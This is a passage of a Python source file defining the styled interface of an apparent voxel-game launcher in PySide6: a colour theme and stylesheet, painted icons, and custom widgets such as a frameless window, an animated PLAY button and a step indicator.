
from __future__ import annotations

import hashlib
import json
import logging
import os
import random
import re
import socket
import threading
import time
import shutil
import struct
import subprocess
import sys
import tempfile
import uuid
import urllib.request
import zipfile
import zlib
from datetime import datetime, timezone
from pathlib import Path
from typing import Callable
import string
from datetime import datetime, timezone
from PySide6.QtCore import (Property, QEasingCurve, QObject, QPointF, QPropertyAnimation, QRectF, QSize, QUrl,
                            QThread, QTimer, Qt, Signal)
from PySide6.QtGui import (QColor, QDesktopServices, QFont, QFontMetrics, QIcon, QLinearGradient,
                           QPainter, QPainterPath, QPen, QPixmap, QPolygonF, QRadialGradient)
from PySide6.QtWidgets import (QApplication, QButtonGroup, QCheckBox, QComboBox, QFileDialog, QFrame,
                               QGraphicsOpacityEffect, QHBoxLayout, QLabel, QLineEdit,
                               QPushButton, QScrollArea, QSizePolicy, QStackedWidget,
                               QVBoxLayout, QWidget)

import config

try:                                  
    import psutil
except ImportError:
    psutil = None





BG = "#0d1017"
SURFACE = "#141923"
SURFACE_2 = "#1a2030"
SURFACE_3 = "#232b3d"
BORDER = "#262e3f"
BORDER_STRONG = "#344058"
TEXT = "#e8edf6"
TEXT_MUTED = "#8f9bb0"
TEXT_DIM = "#5d697d"
ACCENT = "#3ddc97"
ACCENT_2 = "#27b9d6"
ACCENT_L = "#62eeb0"
ACCENT_2_L = "#52d2ea"
ON_ACCENT = "#04281c"
DANGER = "#ff6370"

FONT_FAMILIES = ["Segoe UI Variable Text", "Segoe UI", "Inter", "SF Pro Text",
                 "Helvetica Neue", "Roboto", "Arial"]

_QSS = """
QWidget { color:@TEXT; font-size:13px; }
QLabel { background:transparent; }
QToolTip { background:@SURFACE_3; color:@TEXT; border:1px solid @BORDER_STRONG;
           padding:6px 8px; border-radius:6px; }

#windowCard { background:@BG; border:1px solid @BORDER; border-radius:14px; }
QDialog, QMessageBox { background:@SURFACE; }

QLabel#h1 { font-size:28px; font-weight:700; }
QLabel#h2 { font-size:21px; font-weight:700; }
QLabel#h3 { font-size:14px; font-weight:650; }
QLabel#muted { color:@TEXT_MUTED; }
QLabel#dim { color:@TEXT_DIM; font-size:12px; }
QLabel#eyebrow { color:@ACCENT; font-size:11px; font-weight:700; }
QLabel#error { color:@DANGER; }
QLabel#bigPercent { font-size:46px; font-weight:700; }
QLabel#chip { background:rgba(61,220,151,0.12); color:@ACCENT;
              border:1px solid rgba(61,220,151,0.28); border-radius:10px;
              padding:2px 10px; font-size:11px; font-weight:600; }
QLabel#chipNeutral { background:@SURFACE_3; color:@TEXT_MUTED; border-radius:10px;
                     padding:2px 10px; font-size:11px; font-weight:600; }


QPushButton { background:@SURFACE_3; border:1px solid @BORDER_STRONG; border-radius:10px;
              padding:0 18px; min-height:38px; font-weight:600; }
QPushButton:hover { background:#2b3550; }
QPushButton:disabled { color:@TEXT_DIM; background:@SURFACE_2; border-color:@BORDER; }
QPushButton#primary { border:none; color:@ON_ACCENT;
    background:qlineargradient(x1:0,y1:0,x2:1,y2:0,stop:0 @ACCENT,stop:1 @ACCENT_2); }
QPushButton#primary:hover {
    background:qlineargradient(x1:0,y1:0,x2:1,y2:0,stop:0 @ACCENT_L,stop:1 @ACCENT_2_L); }
QPushButton#primary:pressed { background:@ACCENT; }
QPushButton#primary:disabled { background:@SURFACE_3; color:@TEXT_DIM; }
QPushButton#secondary { background:@SURFACE_2; border:1px solid @BORDER_STRONG; }
QPushButton#secondary:hover { background:@SURFACE_3; }
QPushButton#ghost { background:transparent; border:none; color:@TEXT_MUTED; }
QPushButton#ghost:hover { color:@TEXT; background:@SURFACE_2; }


QLineEdit { background:@SURFACE_2; border:1px solid @BORDER; border-radius:10px;
            padding:0 12px; min-height:38px; selection-background-color:@ACCENT;
            selection-color:@ON_ACCENT; }
QLineEdit:hover { border-color:@BORDER_STRONG; }
QLineEdit:focus { border:1px solid @ACCENT; }
QTextEdit { background:@SURFACE; border:1px solid @BORDER; border-radius:10px; padding:10px;
            color:@TEXT_MUTED; selection-background-color:@ACCENT; selection-color:@ON_ACCENT; }
QComboBox { background:@SURFACE_2; border:1px solid @BORDER; border-radius:10px;
            padding:0 34px 0 12px; min-height:38px; }
QComboBox:hover { border-color:@BORDER_STRONG; }
QComboBox:focus, QComboBox:on { border-color:@ACCENT; }
QComboBox::drop-down { border:none; width:0px; }
QComboBox QAbstractItemView { background:@SURFACE_2; border:1px solid @BORDER_STRONG;
    border-radius:8px; padding:4px; outline:0; selection-background-color:@SURFACE_3; }
QComboBox QAbstractItemView::item { min-height:30px; padding-left:8px; border-radius:6px; }

QSlider::groove:horizontal { height:6px; background:@SURFACE_3; border-radius:3px; }
QSlider::sub-page:horizontal { border-radius:3px;
    background:qlineargradient(x1:0,y1:0,x2:1,y2:0,stop:0 @ACCENT,stop:1 @ACCENT_2); }
QSlider::handle:horizontal { background:#ffffff; width:16px; height:16px;
                             margin:-5px 0; border-radius:8px; }


QScrollArea { border:none; background:transparent; }
QScrollArea > QWidget > QWidget { background:transparent; }
QScrollBar:vertical { background:transparent; width:10px; margin:4px 2px; }
QScrollBar::handle:vertical { background:@BORDER_STRONG; border-radius:3px; min-height:30px; }
QScrollBar::handle:vertical:hover { background:@TEXT_DIM; }
QScrollBar::add-line:vertical, QScrollBar::sub-line:vertical { height:0; }
QScrollBar::add-page:vertical, QScrollBar::sub-page:vertical { background:transparent; }


QFrame#card { background:@SURFACE; border:1px solid @BORDER; border-radius:14px; }
QFrame#row { background:transparent; border-radius:10px; }
QFrame#row:hover { background:@SURFACE_2; }
QFrame#footer { border-top:1px solid @BORDER; background:transparent; }
QFrame#divider { background:@BORDER; max-height:1px; min-height:1px; }
"""


_PALETTE = {n: v for n, v in list(globals().items())
            if n.isupper() and isinstance(v, str) and v.startswith("#")}


def stylesheet() -> str:
    out = _QSS
    for name in sorted(_PALETTE, key=len, reverse=True):      
        out = out.replace("@" + name, _PALETTE[name])
    return out


def apply_theme(app: QApplication) -> None:
    app.setStyle("Fusion")
    font = QFont()
    font.setFamilies(FONT_FAMILIES)
    font.setPixelSize(13)
    font.setStyleStrategy(QFont.PreferAntialias)
    app.setFont(font)
    app.setStyleSheet(stylesheet())





def _poly(*pts: tuple[float, float]) -> QPolygonF:
    return QPolygonF([QPointF(x, y) for x, y in pts])


def _draw(p: QPainter, name: str) -> None:
    if name == "play":
        p.setBrush(p.pen().color())
        p.drawPolygon(_poly((7, 4.5), (19.5, 12), (7, 19.5)))
    elif name == "cube":
        p.drawPolygon(_poly((12, 2.5), (20.5, 7.2), (20.5, 16.8), (12, 21.5), (3.5, 16.8), (3.5, 7.2)))
        p.drawPolyline(_poly((3.5, 7.2), (12, 12), (20.5, 7.2)))
        p.drawLine(QPointF(12, 12), QPointF(12, 21.5))
    elif name == "sliders":
        for y, x in ((6, 8), (12, 16), (18, 10)):
            p.drawLine(QPointF(3, y), QPointF(21, y))
        p.setCompositionMode(QPainter.CompositionMode_Clear)       
        p.setBrush(Qt.black)
        for y, x in ((6, 8), (12, 16), (18, 10)):
            p.drawEllipse(QPointF(x, y), 3.2, 3.2)
        p.setCompositionMode(QPainter.CompositionMode_SourceOver)
        p.setBrush(Qt.NoBrush)
        for y, x in ((6, 8), (12, 16), (18, 10)):
            p.drawEllipse(QPointF(x, y), 2.4, 2.4)
    elif name == "folder":
        p.drawPolyline(_poly((3.5, 8), (3.5, 5.5), (9.5, 5.5), (11.5, 8)))
        p.drawRoundedRect(QRectF(3.5, 8, 17, 11), 2, 2)
    elif name == "check":
        p.drawPolyline(_poly((5, 12.5), (10, 17.5), (19, 7)))
    elif name == "close":
        p.drawLine(QPointF(6, 6), QPointF(18, 18))
        p.drawLine(QPointF(18, 6), QPointF(6, 18))
    elif name == "minimize":
        p.drawLine(QPointF(6, 12), QPointF(18, 12))
    elif name == "user":
        p.drawEllipse(QPointF(12, 8), 4, 4)
        path = QPainterPath(QPointF(4, 21))
        path.cubicTo(4, 16.5, 7.6, 14.5, 12, 14.5)
        path.cubicTo(16.4, 14.5, 20, 16.5, 20, 21)
        p.drawPath(path)
    elif name == "download":
        p.drawLine(QPointF(12, 4), QPointF(12, 15))
        p.drawPolyline(_poly((7, 10.5), (12, 15.5), (17, 10.5)))
        p.drawLine(QPointF(5, 20), QPointF(19, 20))
    elif name == "shield":
        path = QPainterPath(QPointF(12, 3))
        path.lineTo(20, 6)
        path.lineTo(20, 12)
        path.cubicTo(20, 17, 16, 20, 12, 21.5)
        path.cubicTo(8, 20, 4, 17, 4, 12)
        path.lineTo(4, 6)
        path.closeSubpath()
        p.drawPath(path)
        p.drawPolyline(_poly((8.5, 12), (11, 14.5), (15.5, 9.5)))
    elif name == "bolt":
        p.drawPolygon(_poly((13, 2.5), (4.5, 13.5), (11, 13.5), (10, 21.5), (19.5, 10), (13, 10)))
    elif name == "server":
        p.drawRoundedRect(QRectF(3.5, 4, 17, 6.5), 2, 2)
        p.drawRoundedRect(QRectF(3.5, 13.5, 17, 6.5), 2, 2)
        p.drawPoint(QPointF(7.5, 7.25))
        p.drawPoint(QPointF(7.5, 16.75))
    elif name == "clock":
        p.drawEllipse(QPointF(12, 12), 9, 9)
        p.drawPolyline(_poly((12, 7), (12, 12), (15.5, 14)))
    elif name == "search":
        p.drawEllipse(QPointF(10.5, 10.5), 6.5, 6.5)
        p.drawLine(QPointF(15.5, 15.5), QPointF(20.5, 20.5))
    elif name == "chevron":
        p.drawPolyline(_poly((6, 9), (12, 15), (18, 9)))
    elif name == "chip":
        p.drawRoundedRect(QRectF(6.5, 6.5, 11, 11), 2, 2)
        for v in (9.5, 14.5):
            p.drawLine(QPointF(v, 3), QPointF(v, 6.5))
            p.drawLine(QPointF(v, 17.5), QPointF(v, 21))
            p.drawLine(QPointF(3, v), QPointF(6.5, v))
            p.drawLine(QPointF(17.5, v), QPointF(21, v))
    elif name == "news":
        p.drawRoundedRect(QRectF(4, 4, 16, 16), 3, 3)
        p.drawLine(QPointF(8, 9), QPointF(16, 9))
        p.drawLine(QPointF(8, 13), QPointF(16, 13))
        p.drawLine(QPointF(8, 17), QPointF(12, 17))
    elif name == "gauge":
        p.drawArc(QRectF(3, 4.5, 18, 18), -20 * 16, 220 * 16)
        p.drawLine(QPointF(12, 13.5), QPointF(16.2, 9.2))
        p.setBrush(p.pen().color())
        p.drawEllipse(QPointF(12, 13.5), 1.5, 1.5)
        p.setBrush(Qt.NoBrush)
    elif name == "keyboard":
        p.drawRoundedRect(QRectF(2.5, 6, 19, 12), 2.5, 2.5)
        for x in (6.5, 10, 13.5, 17):
            p.drawPoint(QPointF(x, 9.8))
        for x in (6.5, 17):
            p.drawPoint(QPointF(x, 13.2))
        p.drawLine(QPointF(9.5, 14), QPointF(14.5, 14))
    elif name == "signal":
        for x, top in ((5, 15.5), (10, 11.5), (15, 7.5), (20, 3.5)):
            p.drawLine(QPointF(x, 20), QPointF(x, top))
    elif name == "refresh":
        path = QPainterPath()
        path.arcMoveTo(QRectF(4, 4, 16, 16), 40)
        path.arcTo(QRectF(4, 4, 16, 16), 40, 270)
        p.drawPath(path)
        p.drawPolyline(_poly((19.5, 3.5), (19.5, 8.5), (14.5, 8.5)))


def icon_pixmap(name: str, size: int = 20, color: str = "#ffffff", width: float = 1.9, dpr: float = 2.0) -> QPixmap:
    px = QPixmap(int(size * dpr), int(size * dpr))
    px.setDevicePixelRatio(dpr)
    px.fill(Qt.transparent)
    p = QPainter(px)
    p.setRenderHints(QPainter.Antialiasing | QPainter.SmoothPixmapTransform)
    p.scale(size / 24, size / 24)
    pen = QPen(QColor(color), width)
    pen.setCapStyle(Qt.RoundCap)
    pen.setJoinStyle(Qt.RoundJoin)
    p.setPen(pen)
    p.setBrush(Qt.NoBrush)
    _draw(p, name)
    p.end()
    return px


def icon_qicon(name: str, size: int = 20, color: str = "#ffffff") -> QIcon:
    return QIcon(icon_pixmap(name, size, color))





def qc(color: str, alpha: float = 1.0) -> QColor:
    c = QColor(color)
    c.setAlphaF(alpha)
    return c


def label(text: str = "", kind: str = "", wrap: bool = False) -> QLabel:
    lab = QLabel(text)
    if kind:
        lab.setObjectName(kind)
    lab.setWordWrap(wrap)
    if kind == "eyebrow":
        f = lab.font()
        f.setLetterSpacing(QFont.AbsoluteSpacing, 1.6)
        lab.setFont(f)
    return lab


def button(text: str, kind: str = "secondary", icon: str | None = None) -> QPushButton:
    b = QPushButton(text)
    b.setObjectName(kind)
    b.setCursor(Qt.PointingHandCursor)
    if icon:
        color = ON_ACCENT if kind == "primary" else TEXT
        b.setIcon(icon_qicon(icon, 18, color))
        b.setIconSize(QSize(18, 18))
    return b


def card() -> QFrame:
    f = QFrame()
    f.setObjectName("card")
    return f



def draw_voxels(p: QPainter, ox: float, oy: float, s: float, grid: int = 6, seed: int = 7,
                opacity: float = 1.0, palette: tuple[str, ...] = ("#1b6b68", "#27a58f", "#3ddc97")) -> None:
    rnd = random.Random(seed)
    heights = [[0] * grid for _ in range(grid)]
    for i in range(grid):
        for j in range(grid):
            edge = (i + j) / (2 * grid - 2)                       
            heights[i][j] = max(0, min(3, int(rnd.random() * 3.2 * (1.15 - edge) + 0.5 * (1 - edge))))
    w, h = s * 0.866, s * 0.5
    p.save()
    p.setOpacity(opacity)
    p.setPen(QPen(qc("#000000", 0.18), 0.8))
    for i, j in sorted(((i, j) for i in range(grid) for j in range(grid)), key=lambda c: c[0] + c[1]):
        for k in range(heights[i][j]):
            x, y = ox + (i - j) * w, oy + (i + j) * h - k * s
            base = QColor(palette[min(k, len(palette) - 1)])
            faces = (
                (base, [(x, y - s - h), (x + w, y - s), (x, y - s + h), (x - w, y - s)]),
                (base.darker(138), [(x - w, y - s), (x, y - s + h), (x, y + h), (x - w, y)]),
                (base.darker(195), [(x + w, y - s), (x, y - s + h), (x, y + h), (x + w, y)]),
            )
            for color, pts in faces:
                p.setBrush(color)
                p.drawPolygon(QPolygonF([QPointF(a, b) for a, b in pts]))
    p.restore()



class IconButton(QPushButton):
    def __init__(self, name: str, danger: bool = False):
        super().__init__()
        self._name, self._danger, self._hover = name, danger, False
        self.setStyleSheet("QPushButton { min-height:0px; min-width:0px; padding:0px; border:none; background:transparent; }")   
        self.setSizePolicy(QSizePolicy.Fixed, QSizePolicy.Fixed)
        self.setCursor(Qt.PointingHandCursor)
        self.setFlat(True)

    def sizeHint(self) -> QSize:                      
        return QSize(38, 30)

    def enterEvent(self, e):
        self._hover = True
        self.update()

    def leaveEvent(self, e):
        self._hover = False
        self.update()

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        if self._hover:
            p.setPen(Qt.NoPen)
            p.setBrush(qc(DANGER, 0.9) if self._danger else qc(SURFACE_3))
            p.drawRoundedRect(self.rect(), 8, 8)
        color = "#ffffff" if (self._hover and self._danger) else (TEXT if self._hover else TEXT_MUTED)
        px = icon_pixmap(self._name, 16, color, 1.7)
        p.drawPixmap((self.width() - 16) // 2, (self.height() - 16) // 2, px)


class TitleBar(QWidget):
    def __init__(self, window: QWidget, text: str = "", minimize: bool = True):
        super().__init__()
        self.setFixedHeight(46)
        lay = QHBoxLayout(self)
        lay.setContentsMargins(20, 0, 10, 0)
        lay.setSpacing(2)
        self.title = label(text, "dim")
        lay.addWidget(self.title)
        lay.addStretch(1)
        if minimize:
            b = IconButton("minimize")
            b.clicked.connect(window.showMinimized)
            lay.addWidget(b)
        c = IconButton("close", danger=True)
        c.clicked.connect(window.close)
        lay.addWidget(c)

    def mousePressEvent(self, e):
        if e.button() == Qt.LeftButton:
            handle = self.window().windowHandle()
            if handle:
                handle.startSystemMove()


class FramelessWindow(QWidget):
    
    SHADOW = 20
    RADIUS = 14

    def __init__(self, title: str, size: QSize):
        super().__init__()
        self.setWindowTitle(title)
        self.setWindowFlags(Qt.Window | Qt.FramelessWindowHint)
        self.setAttribute(Qt.WA_TranslucentBackground)
        s = self.SHADOW
        self.resize(size.width() + 2 * s, size.height() + 2 * s)
        outer = QVBoxLayout(self)
        outer.setContentsMargins(s, s, s, s)
        self.card = QFrame()
        self.card.setObjectName("windowCard")
        outer.addWidget(self.card)

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        p.setPen(Qt.NoPen)
        s = self.SHADOW
        base = QRectF(self.rect()).adjusted(s, s + 5, -s, -s + 5)
        for i in range(s, 0, -1):
            p.setBrush(qc("#000000", 0.0085 * (1 + (s - i) * 0.16)))
            p.drawRoundedRect(base.adjusted(-i, -i, i, i), self.RADIUS + i, self.RADIUS + i)



class LogoMark(QWidget):
    def __init__(self, size: int = 44):
        super().__init__()
        self._size = size
        self.setFixedSize(size, size)

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        g = QLinearGradient(0, 0, self.width(), self.height())
        g.setColorAt(0, QColor(ACCENT))
        g.setColorAt(1, QColor(ACCENT_2))
        p.setPen(Qt.NoPen)
        p.setBrush(g)
        p.drawRoundedRect(self.rect(), self._size * 0.28, self._size * 0.28)
        ic = int(self._size * 0.58)
        p.drawPixmap((self.width() - ic) // 2, (self.height() - ic) // 2,
                     icon_pixmap("cube", ic, ON_ACCENT, 2.1))


class IconTile(QWidget):
    def __init__(self, name: str, size: int = 40, color: str = ACCENT):
        super().__init__()
        self._name, self._color, self._size = name, color, size
        self.setFixedSize(size, size)

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        p.setPen(Qt.NoPen)
        p.setBrush(qc(self._color, 0.13))
        p.drawRoundedRect(self.rect(), 11, 11)
        ic = int(self._size * 0.5)
        p.drawPixmap((self.width() - ic) // 2, (self.height() - ic) // 2, icon_pixmap(self._name, ic, self._color))



class GradientProgress(QWidget):
    def __init__(self, height: int = 14):
        super().__init__()
        self.setFixedHeight(height)
        self._value, self._phase = 0.0, 0.0
        self._timer = QTimer(self)
        self._timer.setInterval(30)
        self._timer.timeout.connect(self._tick)
        self._timer.start()

    def _tick(self):
        if self.isVisible() and 0 < self._value < 1:
            self._phase = (self._phase + 0.018) % 1.6
            self.update()

    def setValue(self, v: float) -> None:
        self._value = max(0.0, min(1.0, v))
        self.update()

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        h = self.height()
        track = QRectF(0, 0, self.width(), h)
        p.setPen(Qt.NoPen)
        p.setBrush(qc(SURFACE_3))
        p.drawRoundedRect(track, h / 2, h / 2)
        if self._value <= 0:
            return
        w = max(h, self.width() * self._value)
        fill = QRectF(0, 0, w, h)
        g = QLinearGradient(0, 0, self.width(), 0)
        g.setColorAt(0, QColor(ACCENT))
        g.setColorAt(1, QColor(ACCENT_2))
        path = QPainterPath()
        path.addRoundedRect(fill, h / 2, h / 2)
        p.fillPath(path, g)
        if self._value < 1:                                   
            p.save()
            p.setClipPath(path)
            x = (self._phase - 0.3) * w
            sh = QLinearGradient(x, 0, x + w * 0.3, 0)
            sh.setColorAt(0, qc("#ffffff", 0))
            sh.setColorAt(0.5, qc("#ffffff", 0.32))
            sh.setColorAt(1, qc("#ffffff", 0))
            p.fillRect(fill, sh)
            p.restore()


class Toggle(QWidget):
    toggled = Signal(bool)

    def __init__(self, checked: bool = False):
        super().__init__()
        self.setFixedSize(44, 24)
        self.setCursor(Qt.PointingHandCursor)
        self._checked = checked
        self._pos = 1.0 if checked else 0.0
        self._anim = QPropertyAnimation(self, b"knob", self)
        self._anim.setDuration(160)
        self._anim.setEasingCurve(QEasingCurve.OutCubic)

    def _get(self) -> float:
        return self._pos

    def _set(self, v: float) -> None:
        self._pos = v
        self.update()

    knob = Property(float, _get, _set)

    def isChecked(self) -> bool:
        return self._checked

    def setChecked(self, on: bool) -> None:
        self._checked = on
        self._anim.stop()
        self._anim.setEndValue(1.0 if on else 0.0)
        self._anim.setStartValue(self._pos)
        self._anim.start()

    def mouseReleaseEvent(self, e):
        if self.isEnabled() and e.button() == Qt.LeftButton and self.rect().contains(e.position().toPoint()):
            self.setChecked(not self._checked)
            self.toggled.emit(self._checked)

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        if not self.isEnabled():
            p.setOpacity(0.5)
        off, on = QColor(BORDER_STRONG), QColor(ACCENT)
        t = self._pos
        col = QColor(int(off.red() + (on.red() - off.red()) * t),
                     int(off.green() + (on.green() - off.green()) * t),
                     int(off.blue() + (on.blue() - off.blue()) * t))
        p.setPen(Qt.NoPen)
        p.setBrush(col)
        p.drawRoundedRect(self.rect(), 12, 12)
        x = 3 + t * (self.width() - 24 - 3 + 0)
        p.setBrush(QColor("#ffffff") if t > 0.5 else QColor("#c8d0de"))
        p.drawEllipse(QRectF(x, 3, 18, 18))


class CheckBox(QCheckBox):
    def __init__(self, text: str):
        super().__init__(text)
        self.setCursor(Qt.PointingHandCursor)
        self._hover = False

    def sizeHint(self) -> QSize:
        return QSize(self.fontMetrics().horizontalAdvance(self.text()) + 34, 28)

    def hitButton(self, pos) -> bool:
        return self.rect().contains(pos)

    def enterEvent(self, e):
        self._hover = True
        self.update()

    def leaveEvent(self, e):
        self._hover = False
        self.update()

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        box = QRectF(1, (self.height() - 20) / 2, 20, 20)
        if self.isChecked():
            g = QLinearGradient(box.topLeft(), box.bottomRight())
            g.setColorAt(0, QColor(ACCENT))
            g.setColorAt(1, QColor(ACCENT_2))
            p.setPen(Qt.NoPen)
            p.setBrush(g)
            p.drawRoundedRect(box, 6, 6)
            p.drawPixmap(int(box.x()) + 2, int(box.y()) + 2, icon_pixmap("check", 16, ON_ACCENT, 2.6))
        else:
            p.setPen(QPen(QColor(ACCENT if self._hover else BORDER_STRONG), 1.5))
            p.setBrush(qc(SURFACE_2))
            p.drawRoundedRect(box.adjusted(0.75, 0.75, -0.75, -0.75), 6, 6)
        p.setPen(QColor(TEXT))
        p.drawText(QRectF(32, 0, self.width() - 32, self.height()), Qt.AlignVCenter | Qt.AlignLeft, self.text())


class Dropdown(QComboBox):
    def paintEvent(self, e):
        super().paintEvent(e)
        p = QPainter(self)
        p.drawPixmap(self.width() - 28, (self.height() - 14) // 2, icon_pixmap("chevron", 14, TEXT_MUTED, 2.0))


class PlayButton(QPushButton):
    

    def __init__(self, text: str = "PLAY", sub: str = ""):
        super().__init__()
        self._text, self._sub = text, sub
        self._hover, self._busy, self._phase = 0.0, False, 0.0
        self.setCursor(Qt.PointingHandCursor)
        self.setStyleSheet("QPushButton { min-height:0px; min-width:0px; padding:0px; border:none; background:transparent; }")   
        self.setSizePolicy(QSizePolicy.Fixed, QSizePolicy.Fixed)
        self._anim = QPropertyAnimation(self, b"glow", self)
        self._anim.setDuration(180)
        self._timer = QTimer(self)
        self._timer.setInterval(30)
        self._timer.timeout.connect(self._tick)

    def _get(self) -> float:
        return self._hover

    def _set(self, v: float) -> None:
        self._hover = v
        self.update()

    glow = Property(float, _get, _set)

    def sizeHint(self) -> QSize:
        return QSize(236, 70)

    def setSub(self, text: str) -> None:
        self._sub = text
        self.update()

    def setBusy(self, busy: bool, text: str = "LAUNCHING…") -> None:
        self._busy = busy
        self._busy_text = text
        self.setEnabled(not busy)
        if busy:
            self._timer.start()
        else:
            self._timer.stop()
        self.update()

    def _tick(self):
        self._phase = (self._phase + 0.025) % 1.5
        self.update()

    def enterEvent(self, e):
        self._anim.stop()
        self._anim.setEndValue(1.0)
        self._anim.start()

    def leaveEvent(self, e):
        self._anim.stop()
        self._anim.setEndValue(0.0)
        self._anim.start()

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        r = QRectF(self.rect()).adjusted(10, 10, -10, -10)
        p.setPen(Qt.NoPen)
        for i in range(9):                                     
            a = (0.03 + 0.04 * self._hover + (0.02 if self._busy else 0)) * (1 - i / 9)
            p.setBrush(qc(ACCENT, a))
            d = i * 1.1
            p.drawRoundedRect(r.adjusted(-d, -d + 3, d, d + 3), 14 + d, 14 + d)

        lift = 0.10 * self._hover
        g = QLinearGradient(r.topLeft(), r.topRight())
        g.setColorAt(0, QColor(ACCENT).lighter(100 + int(lift * 100)))
        g.setColorAt(1, QColor(ACCENT_2).lighter(100 + int(lift * 100)))
        path = QPainterPath()
        path.addRoundedRect(r, 14, 14)
        p.fillPath(path, g if self.isEnabled() or self._busy else qc(SURFACE_3))

        if self._busy:
            p.save()
            p.setClipPath(path)
            x = r.left() + (self._phase - 0.3) * r.width()
            sh = QLinearGradient(x, 0, x + r.width() * 0.4, 0)
            sh.setColorAt(0, qc("#ffffff", 0))
            sh.setColorAt(0.5, qc("#ffffff", 0.35))
            sh.setColorAt(1, qc("#ffffff", 0))
            p.fillRect(r, sh)
            p.restore()

        main = QFont(self.font())
        main.setPixelSize(17)
        main.setWeight(QFont.Bold)
        main.setLetterSpacing(QFont.AbsoluteSpacing, 2.0)
        sub = QFont(self.font())
        sub.setPixelSize(11)
        sub.setWeight(QFont.DemiBold)

        text = self._busy_text if self._busy else self._text
        icon_w = 0 if self._busy else 26
        p.setPen(QColor(ON_ACCENT))
        if not self._busy:
            p.drawPixmap(int(r.left() + 24), int(r.center().y() - 13), icon_pixmap("play", 26, ON_ACCENT, 1.6))
        tx = r.left() + 24 + (icon_w + 14 if icon_w else 0)
        tr = QRectF(tx, r.top(), r.right() - tx - 12, r.height())
        if self._sub and not self._busy:
            p.setFont(main)
            p.drawText(QRectF(tr.left(), tr.top() + 8, tr.width(), 24), Qt.AlignLeft | Qt.AlignVCenter, text)
            p.setFont(sub)
            p.setPen(qc(ON_ACCENT, 0.72))
            p.drawText(QRectF(tr.left(), tr.top() + 31, tr.width(), 18), Qt.AlignLeft | Qt.AlignVCenter, self._sub)
        else:
            p.setFont(main)
            align = Qt.AlignCenter if self._busy else Qt.AlignLeft | Qt.AlignVCenter
            p.drawText(r if self._busy else tr, align, text)


class HeroBanner(QWidget):
   

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        r = QRectF(self.rect())
        clip = QPainterPath()
        clip.addRoundedRect(r.adjusted(0.5, 0.5, -0.5, -0.5), 16, 16)
        p.setClipPath(clip)
        g = QLinearGradient(r.topLeft(), r.bottomRight())
        g.setColorAt(0, QColor("#0d2b2f"))
        g.setColorAt(0.55, QColor("#102238"))
        g.setColorAt(1, QColor("#141a3a"))
        p.fillRect(r, g)
        glow = QRadialGradient(QPointF(r.width() * 0.78, r.height() * 0.62), r.width() * 0.42)
        glow.setColorAt(0, qc(ACCENT, 0.30))
        glow.setColorAt(1, qc(ACCENT, 0))
        p.fillRect(r, glow)
        glow2 = QRadialGradient(QPointF(r.width() * 0.2, r.height() * 0.0), r.width() * 0.4)
        glow2.setColorAt(0, qc(ACCENT_2, 0.18))
        glow2.setColorAt(1, qc(ACCENT_2, 0))
        p.fillRect(r, glow2)
        s = min(r.height() * 0.17, 46)
        draw_voxels(p, r.width() - s * 5.2, r.height() * 0.34, s, grid=6, seed=11, opacity=0.95)
        draw_voxels(p, r.width() - s * 12.2, r.height() * 0.80, s * 0.5, grid=4, seed=3, opacity=0.35)
        p.setClipping(False)
        p.setPen(QPen(qc("#ffffff", 0.07), 1))
        p.setBrush(Qt.NoBrush)
        p.drawRoundedRect(r.adjusted(0.5, 0.5, -0.5, -0.5), 16, 16)


class SidePanel(QFrame):
    

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        r = QRectF(self.rect())
        path = QPainterPath()
        path.addRoundedRect(QRectF(0, 0, r.width() + FramelessWindow.RADIUS, r.height()),
                            FramelessWindow.RADIUS - 1, FramelessWindow.RADIUS - 1)
        p.setClipPath(path)
        g = QLinearGradient(0, 0, 0, r.height())
        g.setColorAt(0, QColor("#0f2c30"))
        g.setColorAt(1, QColor("#0a1018"))
        p.fillRect(r, g)
        glow = QRadialGradient(QPointF(r.width() * 0.5, r.height() * 1.02), r.width() * 0.9)
        glow.setColorAt(0, qc(ACCENT, 0.22))
        glow.setColorAt(1, qc(ACCENT, 0))
        p.fillRect(r, glow)
        draw_voxels(p, r.width() * 0.56, r.height() - 118, 26, grid=5, seed=5, opacity=0.5)
        p.setClipping(False)
        p.setPen(QPen(qc("#ffffff", 0.06), 1))
        p.drawLine(QPointF(r.width() - 0.5, 0), QPointF(r.width() - 0.5, r.height()))


class StepIndicator(QWidget):
    ROW = 46

    def __init__(self, steps: list[str]):
        super().__init__()
        self._steps, self._current = steps, 0
        self.setFixedHeight(self.ROW * len(steps))
        self.setMinimumWidth(180)

    def setCurrent(self, i: int) -> None:
        self._current = i
        self.update()

    def paintEvent(self, e):
        p = QPainter(self)
        p.setRenderHint(QPainter.Antialiasing)
        f = QFont(self.font())
        f.setPixelSize(13)
        for i, name in enumerate(self._steps):
            cy = self.ROW * i + self.ROW / 2
            cx = 14
            done, cur = i < self._current, i == self._current
            if i < len(self._steps) - 1:                     
                p.setPen(QPen(QColor(ACCENT) if done else qc("#ffffff", 0.10), 2))
                p.drawLine(QPointF(cx, cy + 14), QPointF(cx, cy + self.ROW - 14))
            if done:
                g = QLinearGradient(cx - 11, cy - 11, cx + 11, cy + 11)
                g.setColorAt(0, QColor(ACCENT))
                g.setColorAt(1, QColor(ACCENT_2))
                p.setPen(Qt.NoPen)
                p.setBrush(g)
                p.drawEllipse(QPointF(cx, cy), 11, 11)
                p.drawPixmap(int(cx - 7), int(cy - 7), icon_pixmap("check", 14, ON_ACCENT, 2.8))
            elif cur:
                p.setPen(QPen(QColor(ACCENT), 2))
                p.setBrush(qc(ACCENT, 0.14))
                p.drawEllipse(QPointF(cx, cy), 11, 11)
                p.setPen(Qt.NoPen)
                p.setBrush(QColor(ACCENT))
                p.drawEllipse(QPointF(cx, cy), 4, 4)
            else:
